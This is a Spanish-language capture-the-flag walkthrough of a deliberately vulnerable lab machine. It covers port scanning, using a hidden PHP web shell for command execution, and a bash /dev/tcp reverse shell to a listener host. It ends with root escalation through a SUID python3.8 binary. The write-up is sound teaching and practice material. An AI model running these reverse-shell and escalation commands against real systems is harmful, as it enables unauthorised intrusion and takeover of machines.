# Máquina Walking Dead

#### OS: Linux
#### Tier: Facil
#### IP de ejemplo: 172.17.0.2

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 172.17.0.2
```
```
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
```

puerto 22 (SSH) y 80, alojando una web. Al entrar vemos lo siguiente:

![imagen](assets/twd-front.png)

no hay botones ni nada, investigando el código fuente vemos un archivo oculto

![imagen](assets/twd-shell.png)

si entramos y tratamos de ejecutar un comando, como si fuese una shell que subimos nosotros, funciona, tenemos RCE
```
http://172.17.0.2/hidden/.shell.php?cmd=id

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Initial Infiltration

para establecer una reverse shell hagamos la típica por `/dev/tcp`, encodeando el `&` manualmente:

bash -c 'bash -i >%26 /dev/tcp/172.17.0.1/8443 0>%261'

establecemos un listener con `netcat` en el puerto 8443 y damos al enter en el navegador para iniciar la shell
```
❯ nc -lvnp 8443
Listening on 0.0.0.0 8443
Connection received on 172.17.0.2 51432
bash: cannot set terminal process group (23): Inappropriate ioctl for device
bash: no job control in this shell
www-data@97f592fe13d5:/var/www/html/hidden$ 
```

y estabilizamos la shell

1. `script /dev/null -c bash` -> inicia una pseudo consola. Output esperado: Script started, output log file is '/dev/null'.
2. Pulsar Ctrl + z, esto deja la shell en el background y nos permite tratar la tty
3. tratar la tty desde nuestra shell, la que sale tras hacer el paso anterior: stty raw -echo;fg
4. escribimos `reset xterm` para resetear la terminal y obtener una xterm


## Privilege Escalation

vemos que hay varios usuarios, pero no tienen nada en sus directorios, son un rabbit hole. 
Listando permisos SUID vemos lo siguiente: 
```
www-data@97f592fe13d5:/var/www/html/hidden$ find / -perm -4000 2>/dev/null
...
/usr/bin/python3.8
```
es el típico vector de escalada de privilegios, esta vez directamente como www-data. 
```
python3.8 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
# whoami
root
```


#### Resumen: shell.php, python3.8 SUID

